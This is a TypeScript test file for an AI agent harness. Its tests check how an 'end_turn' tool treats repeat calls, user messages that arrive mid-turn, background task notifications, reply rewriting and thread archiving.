  const r = await call('end_turn', input);
  assert.equal(r.error, false);
  assert.match(r.text, /Needs you/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  const summary = h.events(thread.id).find((e) => e.type === 'assistant.text' && 'summary' in e && e.summary);
  assert.ok(summary, 'a summary text after the call');
  assert.equal(summary.type === 'assistant.text' && summary.text, '- Fixed the slug bug.\n- [Tests pass](work:npm test).');
  assert.equal(summary.type === 'assistant.text' && summary.itemId, 'e1.summary');
  assert.match(h.runner.get(thread.id).preview ?? '', /^- Fixed the slug bug/);
  // Text written after it is dropped, as after any accepted end_turn.
  s.text('m2', 'All in the card above.');
  assert.ok(!h.events(thread.id).some((e) => e.type === 'assistant.text' && e.text === 'All in the card above.'));
  s.out({ kind: 'event', event: { type: 'reasoning', itemId: 'r1', text: "I'd already wrapped up." } });
  assert.ok(!h.events(thread.id).some((e) => e.type === 'reasoning'), 'thinking after it is dropped too');
  s.result('completed');
  await tick();
  // needs came from the asks.
  assert.equal(h.runner.get(thread.id).needs, 'you');
});

// Opus once sent its card four times in one turn (29 Oct 2026).
test('end_turn is taken once a turn', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  toolCall(s, 'e1', END_TURN, { summary: ['Done.'] });
  const r1 = await call('end_turn', { summary: ['Done.'] });
  assert.equal(r1.error, false);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r1.text, truncated: false, images: [] } });
  toolCall(s, 'e2', END_TURN, { summary: ['Done again.'] });
  const r2 = await call('end_turn', { summary: ['Done again.'] });
  assert.equal(r2.error, true);
  assert.match(r2.text, /Already ended/);
});

// Thread 0222c475 (13 Nov 2026): Mike's "Should we get it into production?"
// landed just before the end_turn that closed off his last answers, and the
// agent read it with that call's result. Its reply asked for a go over a
// done card, and a second end_turn would have been "Already ended".
test('end_turn written before the agent could read a new message is refused, and the next is taken', async () => {
  for (const oneReply of [true, false]) {
    const h = makeHarness();
    const { thread, s } = start(h, 'Not yet');
    const { call } = tools(h, thread.id, undefined, () => oneReply);
    const send = async (itemId: string, input: Record<string, unknown>) => {
      toolCall(s, itemId, END_TURN, input);
      const r = await call('end_turn', input);
      s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
      return r;
    };
    s.text('m1', 'Noted, not releasing yet.');
    // The message is in the events, and the CLI hasn't started on it.
    h.runner.send(thread.id, 'Should we get it into production?');
    let unread = true;
    s.unreadMessage = () => {
      const was = unread;
      unread = false;
      return was;
    };
    const first = await send('e1', oneReply ? { headline: 'Not released yet', needs: 'nothing' } : { needs: 'nothing', summary: ['Left it on main.'] });
    assert.equal(first.error, true, `${oneReply}: ${first.text}`);
    assert.match(first.text, /^Not ended: the user sent a message while you were writing this call/);
    assert.doesNotMatch(first.text, /answer it/i, 'with one reply the answer comes after end_turn');
    // It reads the message with that refusal, and asks.
    s.text('m2', 'Yes, I think it is ready to go live.');
    const ask = oneReply
      ? { headline: 'Ready to release', needs: 'you', asks: [{ question: 'Release the examples page to convex.dev?', options: [{ label: 'Go', does: 'I go ahead now' }, { label: 'Not yet', does: 'I wait for your go-ahead' }] }] }
      : { needs: 'you', summary: ['It is ready to go live.'], asks: [{ action: 'Release the examples page to convex.dev?', why: 'It is approved and on main.', options: [{ label: 'Go', does: 'I go ahead now' }, { label: 'Not yet', does: 'I wait for your go-ahead' }] }] };
    const second = await send('e2', ask);
    assert.equal(second.error, false, `${oneReply}: ${second.text}`);
    assert.match(second.text, /Needs you/);
    if (oneReply) s.text('m3', 'It is approved, on main, and the only commit that would go out.');
    // The CLI folded the message into the turn, so one result answers both.
    const ids = s.sent.map((m) => m.id!);
    s.result('completed', undefined, undefined, { answered: ids, answers: ids[1], queuedTurns: 0 });
    await tick();
    assert.equal(h.runner.get(thread.id).needs, 'you', `${oneReply}: the card is the second call's`);
  }
});

test('an ACP end_turn refusal tells the agent to finish without it and drops its yield text until rollover', async () => {
  const h = makeHarness();
  const { thread, s } = start(h, 'Not yet');
  const { call } = tools(h, thread.id, undefined, () => true, { provider: 'codex', unreadRefusal: 'nextPrompt' });
  s.text('m1', 'Noted, not releasing yet.');
  h.runner.send(thread.id, 'Should we get it into production?');
  s.unreadMessage = () => true;
  const input = { headline: 'Not released yet', needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, input);
  const r = await call('end_turn', input);
  assert.equal(r.error, true);
  assert.match(r.text, /^Not ended: the user sent a message while you were writing this call/);
  assert.doesNotMatch(r.text, /It comes with this result/);
  assert.match(r.text, /does not come with this result/);
  assert.match(r.text, /without end_turn/);
  assert.match(r.text, /next input/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: r.text, truncated: false, images: [] } });
  // Closing yield deltas and text emitted just to finish Prompt 0 are dropped.
  s.out({ kind: 'delta', delta: { type: 'assistant.text.delta', itemId: 'y1', text: 'Yielding to read...' } });
  s.text('y1', 'Yielding to read the incoming message before calling end_turn.');
  assert.ok(!h.events(thread.id).some((e) => e.type === 'assistant.text' && e.itemId === 'y1'), 'yield text must not enter transcript');
  assert.notEqual(h.runner.get(thread.id).preview, 'Yielding to read the incoming message before calling end_turn.');
  // Part 0 finishes; the runner rolls over to the queued follow-up (Part 1).
  const ids = s.sent.map((m) => m.id!);
  s.result('completed', undefined, undefined, { answered: [ids[0]], answers: ids[0], queuedTurns: 1 });
  await tick();
  // In Part 1, a normal reply after an accepted end_turn is kept.
  s.unreadMessage = () => false;
  const input2 = { headline: 'Ready for prod', needs: 'nothing' };
  toolCall(s, 'e2', END_TURN, input2);
  const r2 = await call('end_turn', input2);
  assert.equal(r2.error, false);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: r2.text, truncated: false, images: [] } });
  s.text('m2', 'Here is the real reply.');
  s.result('completed', undefined, undefined, { answered: [ids[1]], answers: ids[1], queuedTurns: 0 });
  await tick();
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text').map((e) => e.text);
  assert.ok(texts.includes('Here is the real reply.'), texts.join(' | '));
  assert.ok(!texts.some((t) => t.includes('Yielding to read')), texts.join(' | '));
});

test('a non-end_turn tool printing the nextPrompt refusal text cannot trigger yielding', async () => {
  const h = makeHarness();
  const { thread, s } = start(h, 'Check the logs');
  toolCall(s, 'b1', 'Bash', { command: 'echo oops' });
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'b1', ok: false, text: unreadMessageRefusal('nextPrompt'), truncated: false, images: [] } });
  s.text('m1', 'The command printed that string.');
  assert.ok(h.events(thread.id).some((e) => e.type === 'assistant.text' && e.itemId === 'm1'));
});

// From Codex's review of that fix. A sub-agent shares the handler, and its
// call never reaches the thread's events: it mustn't use up the refusal.
test("a sub-agent's end_turn does not use up the refusal for a message its parent has not read", async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  let asked = 0;
  s.unreadMessage = () => {
    asked++;
    return true;
  };
  h.runner.send(thread.id, 'One more thing');
  // No tool.call for it in the thread: the sub-agent's.
  const sub = await call('end_turn', { headline: 'Sub-agent done', needs: 'nothing' });
  assert.equal(asked, 0);
  assert.doesNotMatch(sub.text, /the user sent a message/);
  toolCall(s, 'e1', END_TURN, { headline: 'Done', needs: 'nothing' });
  const own = await call('end_turn', { headline: 'Done', needs: 'nothing' });
  assert.equal(asked, 1);
  assert.match(own.text, /^Not ended: the user sent a message/);
});

// And a first call's arguments stand as the card of a turn that ends with no
// other (a refused one that had no reply yet, say). Not this one's: they are
// about the turn before the message.
test('an end_turn refused for an unread message does not leave its card behind', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  s.text('m1', 'Noted, not releasing yet.');
  h.runner.send(thread.id, 'Should we get it into production?');
  s.unreadMessage = () => true;
  const input = { headline: 'Not released yet', needs: 'nothing', archive: true };
  toolCall(s, 'e1', END_TURN, input);
  const r = await call('end_turn', input);
  assert.equal(r.error, true);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: r.text, truncated: false, images: [] } });
  // It answers, asking in words, and stops without another end_turn.
  s.text('m2', 'Yes, it is ready.\n\n**What I need from you**\n1. Say go and I will merge main into prod.');
  const ids = s.sent.map((m) => m.id!);
  s.result('completed', undefined, undefined, { answered: ids, answers: ids[1], queuedTurns: 0 });
  await tick();
  const t = h.runner.get(thread.id);
  assert.equal(t.needs, 'you', "the reply's own ask, not the refused call's done card");
  assert.equal(t.archivedAt, undefined, 'nor its archive');
});

// The Stop hook found the reply asking over a done card and sent the turn
// back (adapter.ts, onStop; needs.ts, REPLY_ASKS). The end_turn that follows
// is the card, the reply already written stands, and anything else the agent
// writes on the way is dropped.
test('one reply: a turn sent back for a card its reply asked for takes one more end_turn, and keeps its reply', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  const first = await send('e1', { headline: 'Ready to go live', needs: 'nothing' });
  assert.match(first.text, /Now write your reply/);
  s.text('m1', "Yes, it's ready.\n\nSay go and I'll merge main into prod.");
  s.out({ kind: 'endTurnNudge', reopen: true });
  // Words on the way to the card aren't a second reply.
  s.out({ kind: 'event', event: { type: 'reasoning', itemId: 'r1', text: 'Right, that needs a card.' } });
  s.text('m2', 'Adding the card.');
  const second = await send('e2', { headline: 'Release the examples page?', needs: 'you', asks: [{ question: 'Release the examples page to convex.dev?', options: [{ label: 'Go', does: 'I go ahead now' }, { label: 'Not yet', does: 'I wait for your go-ahead' }] }] });
  assert.equal(second.error, false, second.text);
  assert.match(second.text, /will wait in Needs you/);
  assert.match(second.text, /your message above is the reply/);
  s.text('m3', 'Card added.');
  // Only that one: the next is a repeat again.
  const third = await send('e3', { headline: 'Again', needs: 'nothing' });
  assert.match(third.text, /Already ended/);
  s.result('completed');
  await tick();
  // The apps take a turn's reply from after its last card, so the reply is
  // written again under the new one (from Codex's review: left where it was,
  // the Mac apps showed it with whatever the agent said before its first
  // end_turn).
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text').map((e) => e.type === 'assistant.text' && [e.itemId, e.final, e.text]);
  const reply = "Yes, it's ready.\n\nSay go and I'll merge main into prod.";
  assert.deepEqual(texts, [['m1', true, reply], ['e2.reply', true, reply]], 'the reply, and nothing the agent wrote on the way');
  const order = h.events(thread.id).filter((e) => (e.type === 'tool.result' && e.itemId === 'e2') || (e.type === 'assistant.text' && e.itemId === 'e2.reply')).map((e) => e.type);
  assert.deepEqual(order, ['tool.result', 'assistant.text'], 'under the card it belongs to');
  assert.ok(!h.events(thread.id).some((e) => e.type === 'reasoning'));
  const t = h.runner.get(thread.id);
  assert.equal(t.needs, 'you');
  assert.equal(t.preview, 'Release the examples page?');
});

// The Stop hook found the reply linking a file that isn't there and sent the
// turn back (adapter.ts, onStop; needs.ts, missingLinksNudge). The end_turn
// that follows is taken and asks for a whole new reply, even with no work in
// between (it isn't told the reply above stands), and what it says on the way
// is dropped. A message sent meanwhile takes the rewrite off.
test('one reply: a turn sent back for a dead file link ends again and writes a new reply', async () => {
  for (const work of [true, false]) {
    const h = makeHarness();
    const { thread, s } = start(h);
    const { call } = tools(h, thread.id, undefined, () => true);
    const send = async (itemId: string, input: Record<string, unknown>) => {
      toolCall(s, itemId, END_TURN, input);
      const r = await call('end_turn', input);
      s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
      return r;
    };
    await send('e1', { headline: 'Clip ready', needs: 'nothing' });
    s.text('m1', 'Here it is: [clip.mp4](~/misc/clip.mp4).');
    s.out({ kind: 'endTurnNudge', reopen: true, rewrite: true });
    assert.equal(h.runner.replyRewrite(thread.id), true);
    s.text('m2', 'Looking for it.');
    if (work) toolCall(s, 'b1', 'Bash', { command: 'ls ~/misc/video' });
    const again = await send('e2', { headline: 'Clip ready', needs: 'nothing' });
    assert.equal(again.error, false, again.text);
    assert.match(again.text, /Now write your reply/, `work in between: ${work}`);
    assert.equal(h.runner.replyRewrite(thread.id), false, 'used up by the end_turn it was for');
    s.text('m3', 'Here it is: [clip.mp4](~/misc/video/clip.mp4).');
    s.result('completed');
    await tick();
    const finals = h.events(thread.id).filter((e) => e.type === 'assistant.text' && e.final).map((e) => e.type === 'assistant.text' && e.text);
    assert.deepEqual(finals, ['Here it is: [clip.mp4](~/misc/clip.mp4).', 'Here it is: [clip.mp4](~/misc/video/clip.mp4).'], 'the new reply under the new card; nothing said on the way');
  }
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  toolCall(s, 'e1', END_TURN, { needs: 'nothing' });
  const r = await call('end_turn', { needs: 'nothing' });
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  s.text('m1', 'Here it is: [clip.mp4](~/misc/clip.mp4).');
  s.out({ kind: 'endTurnNudge', reopen: true, rewrite: true });
  h.runner.send(thread.id, 'Actually, never mind the clip', [], {});
  assert.equal(h.runner.replyRewrite(thread.id), false, 'a new message takes it off');
});

// From Codex's review: the card's first try is refused, the agent does the
// step itself, and by its next try the reply is behind that work. It's asked
// for a whole reply, which takes the first one's place.
test('one reply: a reopened turn that worked before its card is asked for its reply whole', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  await send('e1', { headline: 'Ready', needs: 'nothing' });
  s.text('m1', "It's ready, and here is why in full.\n\nSay go and I'll merge main into prod.");
  s.out({ kind: 'endTurnNudge', reopen: true });
  const offer = { headline: 'Release?', needs: 'you', asks: [{ question: 'Merge main into prod?', options: [{ label: 'Done', does: 'I continue from here' }, { label: 'Can you do it?', does: 'I try the step myself' }] }] };
  const refused = await send('e2', offer);
  assert.match(refused.text, /^Not ended: this card hands the user a step to do/);
  toolCall(s, 'b1', 'Bash', { command: 'git push origin main:prod' });
  toolResult(s, 'b1');
  const third = await send('e3', { headline: 'Released', needs: 'nothing' });
  assert.equal(third.error, false, third.text);
  assert.match(third.text, /Now write your reply/);
  assert.match(third.text, /Give a self-contained answer/);
  s.text('m2', 'Released: main is on prod, and /examples loads.');
  s.result('completed');
  await tick();
  const finals = h.events(thread.id).filter((e) => e.type === 'assistant.text' && e.final).map((e) => e.type === 'assistant.text' && e.itemId);
  assert.deepEqual(finals, ['m1', 'm2'], 'no copy of the first reply: the new one is the reply');
  assert.equal(h.runner.get(thread.id).needs, 'nothing');
});

// From Codex's second review. A reply written as two blocks is two final
// texts, and both go under the corrected card, not just the closing question.
test('one reply: a reply in two blocks is written whole under the corrected card', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  await send('e1', { headline: 'Two ways to do it', needs: 'nothing' });
  s.text('m1', 'There are two ways: the quick one and the thorough one, and here is each in full.');
  s.text('m2', 'Which should we use?');
  s.out({ kind: 'endTurnNudge', reopen: true });
  await send('e2', { headline: 'Pick one', needs: 'you', asks: [{ question: 'Which way?', options: [{ label: 'Quick', does: 'I run a quick check' }, { label: 'Thorough', does: 'I check every case' }] }] });
  const copy = h.events(thread.id).find((e) => e.type === 'assistant.text' && e.itemId === 'e2.reply');
  assert.equal(copy?.type === 'assistant.text' && copy.text, 'There are two ways: the quick one and the thorough one, and here is each in full.\n\nWhich should we use?');
});

// ...and a message Alex sends between the nudge and the card gets its own
// answer and card: the reply from before it isn't written again as if it
// answered him.
test('one reply: a message sent after the nudge takes over from the card it asked for', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  await send('e1', { headline: 'Ready', needs: 'nothing' });
  s.text('m1', "It's ready. Say go and I'll merge main into prod.");
  s.out({ kind: 'endTurnNudge', reopen: true });
  h.runner.send(thread.id, 'Actually, hold off until Monday.');
  assert.equal(h.runner.cardReopened(thread.id), false);
  s.text('m2', "Holding off: I'll leave it on main until Monday.");
  const r = await send('e2', { headline: 'Held until Monday', needs: 'nothing' });
  assert.equal(r.error, false, r.text);
  assert.ok(!h.events(thread.id).some((e) => e.type === 'assistant.text' && e.itemId === 'e2.reply'), 'the old reply is not written again');
  assert.ok(h.events(thread.id).some((e) => e.type === 'assistant.text' && e.itemId === 'm2'), 'his answer shows');
});

// Without that nudge a second end_turn is still a repeat, and one that came
// before any end_turn changes nothing.
test('one reply: only a turn that had its end_turn is reopened for a card', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  s.text('m0', 'Which do you want first?');
  // The plain nudge (no end_turn yet) doesn't reopen anything.
  s.out({ kind: 'endTurnNudge' });
  assert.equal(h.runner.cardReopened(thread.id), false);
  s.out({ kind: 'endTurnNudge', reopen: true });
  assert.equal(h.runner.cardReopened(thread.id), false, 'nothing to reopen before an end_turn is taken');
  toolCall(s, 'e1', END_TURN, { headline: 'Pick one', needs: 'nothing' });
  const r = await call('end_turn', { headline: 'Pick one', needs: 'nothing' });
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: !r.error, text: r.text, truncated: false, images: [] } });
  toolCall(s, 'e2', END_TURN, { headline: 'Pick one', needs: 'you', asks: [{ question: 'Which first?' }] });
  const again = await call('end_turn', { headline: 'Pick one', needs: 'you', asks: [{ question: 'Which first?' }] });
  assert.match(again.text, /Already ended/);
});

// Thread 46de9389 (7 Nov 2026): a `tb land` sent to the background finished
// just before the agent's "landing now" end_turn, in the same CLI turn. The
// CLI handed the agent its notification with that end_turn's result, and the
// real report's end_turn was refused, so the card kept "landing now".
test('a background task that finishes around end_turn opens the turn again once the agent has read it', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "Land" completed (exit code 0)', wake: true } });
  s.text('m1', 'tb land is still running. I will finish up when it lands.');
  const first = await send('e1', { headline: 'Landing now', needs: 'nothing' });
  assert.equal(first.error, false);
  // The agent reads the notification, and carries on.
  toolCall(s, 'b1', 'Bash', { command: 'git push' });
  toolResult(s, 'b1');
  s.text('m2', 'Landed on main and pushed.');
  const second = await send('e2', { headline: 'Landed and pushed', needs: 'nothing' });
  assert.equal(second.error, false, second.text);
  assert.ok(h.events(thread.id).some((e) => e.type === 'assistant.text' && e.text === 'Landed on main and pushed.'), 'the report is kept');
  assert.equal(h.runner.get(thread.id).preview, 'Landed and pushed');
  s.result('completed');
  await tick();
  assert.equal(h.runner.get(thread.id).preview, 'Landed and pushed');
});

// From Codex's review: a repeat the agent was already writing when the note
// came wasn't written with it, so it's refused, and the call after it is not.
test('a background task that finishes after end_turn opens the turn from the step after the next result', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  s.text('m1', 'Waiting on the build.');
  await send('e1', { headline: 'Building', needs: 'nothing', summary: ['Started the build.'] });
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "Build" completed (exit code 0)', wake: true } });
  const stale = await send('e2', { headline: 'Building still', needs: 'nothing' });
  assert.equal(stale.error, true);
  assert.match(stale.text, /Already ended/);
  s.text('m2', 'The build passed, and here is what it found in full.');
  assert.ok(h.events(thread.id).some((e) => e.type === 'assistant.text' && e.itemId === 'm2'), 'the report is kept');
  assert.equal(h.runner.get(thread.id).preview, 'The build passed, and here is what it found in full.');
  const third = await send('e3', { headline: 'Built', needs: 'nothing' });
  assert.equal(third.error, false, third.text);
  assert.equal(h.runner.get(thread.id).preview, 'Built');
});

// From Codex's review: results that come back together are one step, so a
// Bash result just before end_turn's own doesn't count as the agent reading it.
test('a background task read with a batch of results opens the turn after the whole batch', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  s.text('m1', 'Pushing, and that is it.');
  toolCall(s, 'b1', 'Bash', { command: 'git push' });
  const input = { headline: 'Pushing', needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, input);
  const r1 = await call('end_turn', input);
  assert.equal(r1.error, false);
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "Land" completed (exit code 0)', wake: true } });
  toolResult(s, 'b1');
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r1.text, truncated: false, images: [] } });
  s.text('m2', 'Landed and pushed.');
  assert.ok(h.events(thread.id).some((e) => e.type === 'assistant.text' && e.itemId === 'm2'), 'the report is kept');
  const again = { headline: 'Landed', needs: 'nothing' };
  toolCall(s, 'e2', END_TURN, again);
  const r2 = await call('end_turn', again);
  assert.equal(r2.error, false, r2.text);
});

// From Codex's review: the agent may stop without another end_turn while
// other background work runs, and the ask its reply had still stands.
test('one reply: an ask taken from the reply stands through a wake with no new end_turn', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const input = { headline: 'Ready', needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, input);
  const r = await call('end_turn', input);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: !r.error, text: r.text, truncated: false, images: [] } });
  s.text('m1', 'It is ready.\n\n**What I need from you**\n1. Press Bring Them In, then tell me how it went.');
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "Build" completed (exit code 0)', wake: true } });
  toolCall(s, 'b1', 'Bash', { command: 'cat build.log' });
  toolResult(s, 'b1');
  s.text('m2', 'The other build passed too.');
  s.result('completed');
  await tick();
  assert.equal(h.runner.get(thread.id).needs, 'you');
});

// From Codex's review, round two: the SDK can run a call before its frame
// reaches the events, so a call with the wake handed over and no step since
// is the agent's step after reading it.
test('a background task handed over just before an end_turn whose frame has not landed yet', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "Land" completed (exit code 0)', wake: true } });
  s.text('m1', 'Still landing.');
  const input = { headline: 'Landing', needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, input);
  const r1 = await call('end_turn', input);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r1.text, truncated: false, images: [] } });
  const r2 = await call('end_turn', { headline: 'Landed', needs: 'nothing', summary: ['Landed and pushed.'] });
  assert.equal(r2.error, false, r2.text);
});

test('two background tasks, the second after the first was handed over, open the turn twice', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  const note = (what: string) => s.out({ kind: 'event', event: { type: 'system.note', text: `Background command "${what}" completed (exit code 0)`, wake: true } });
  note('Build');
  s.text('m1', 'Waiting on the build and the tests.');
  await send('e1', { headline: 'Waiting', needs: 'nothing' });
  note('Tests');
  s.text('m2', 'The build passed.');
  assert.equal((await send('e2', { headline: 'Built', needs: 'nothing' })).error, false);
  s.text('m3', 'The tests passed too.');
  const third = await send('e3', { headline: 'Built and tested', needs: 'nothing' });
  assert.equal(third.error, false, third.text);
  assert.equal(h.runner.get(thread.id).preview, 'Built and tested');
});

test('one reply: a report written after a wake is marked as the reply too', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const input = { headline: 'Landing', needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, input);
  const r = await call('end_turn', input);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: !r.error, text: r.text, truncated: false, images: [] } });
  s.text('m1', 'Still landing.');
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "Land" completed (exit code 0)', wake: true } });
  toolCall(s, 'b1', 'Bash', { command: 'git push' });
  toolResult(s, 'b1');
  s.text('m2', 'Landed and pushed.');
  const m2 = h.events(thread.id).find((e: { type: string; itemId?: string }) => e.type === 'assistant.text' && e.itemId === 'm2');
  assert.equal(m2?.final, true);
});

test('a background task the agent had read before its end_turn still leaves a repeat refused', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  const send = async (itemId: string, input: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };
  s.out({ kind: 'event', event: { type: 'system.note', text: 'Background command "Build" completed (exit code 0)', wake: true } });
  toolCall(s, 'b1', 'Bash', { command: 'cat build.log' });
  toolResult(s, 'b1');
  s.text('m1', 'The build passed.');
  await send('e1', { headline: 'Built', needs: 'nothing' });
  const again = await send('e2', { headline: 'Built again', needs: 'nothing' });
  assert.equal(again.error, true);
  assert.match(again.text, /Already ended/);
  assert.equal(h.runner.get(thread.id).preview, 'Built');
});

// Thread cdfccbc3 (1 Nov 2026): "Archive" sent from the phone just after
// end_turn, with both ways to do it refused. The agent scheduled a message to
// itself a minute later, and only that looked like an answer.
test('one reply: a message that arrives after end_turn can have the thread archived', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const result = (itemId: string, r: { text: string; error: boolean }) =>
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
  const first = { headline: 'Fixed', needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, first);
  result('e1', await call('end_turn', first));
  h.runner.send(thread.id, 'Archive');
  s.text('m1', 'That is fixed.');
  // The CLI finishes the turn it was on, then runs the message as its next,
  // all inside the one thread turn.
  const [firstId, secondId] = s.sent.map((m) => m.id!);
  s.result('completed', undefined, undefined, { answered: [firstId], answers: firstId, queuedTurns: 1 });
  assert.equal(h.runner.get(thread.id).archivedAt, undefined);
  const again = { headline: 'Archiving', needs: 'nothing', archive: true };
  toolCall(s, 'e2', END_TURN, again);
  const r = await call('end_turn', again);
  assert.equal(r.error, false);
  assert.match(r.text, /^Noted: this thread is done/);
  result('e2', r);
  s.text('m2', 'Archiving this now.');
  assert.equal(h.runner.get(thread.id).archivedAt, undefined);
  s.result('completed', undefined, undefined, { answered: [secondId], answers: secondId, queuedTurns: 0 });
  await tick();
  assert.ok(h.runner.get(thread.id).archivedAt, 'archived once the turn is over');
});

// Thread 7ac017b7 (3 Nov 2026), from the card through to the event the app draws.
test('one reply: a reply that writes its card out again keeps the card and loses the repeat', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const input = { headline: 'Ready', asks: [{ question: 'Press Bring Them In on build-box.' }] };
  // The first call hears the try-first note (a step), the second stands.
  for (const itemId of ['e0', 'e1']) {
    toolCall(s, itemId, END_TURN, input);
    const r = await call('end_turn', input);
    assert.equal(r.error, itemId === 'e0', r.text);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
  }
  s.text('m1', 'It is ready.\n\n**What I need from you**\n1. Press Bring Them In, then tell me how it went.');
  s.result('completed');
  const reply = h.events(thread.id).find((e: { type: string; itemId?: string }) => e.type === 'assistant.text' && e.itemId === 'm1');
  assert.equal(reply.text, 'It is ready.');
  assert.equal(reply.final, true);
  const t = h.runner.get(thread.id);
  assert.equal(t.needs, 'you');
  assert.deepEqual(t.asks?.map((a: { action: string }) => a.action), ['Press Bring Them In on build-box.']);
  assert.equal(h.events(thread.id).at(-1).needsFrom, 'tool');
});

test('a message after end_turn takes back an archive it asked for', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, undefined, () => true);
  const input = { needs: 'nothing', archive: true };
  toolCall(s, 'e1', END_TURN, input);
  const r = await call('end_turn', input);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  h.runner.send(thread.id, "Wait, don't, one more thing");
  const [firstId, secondId] = s.sent.map((m) => m.id!);
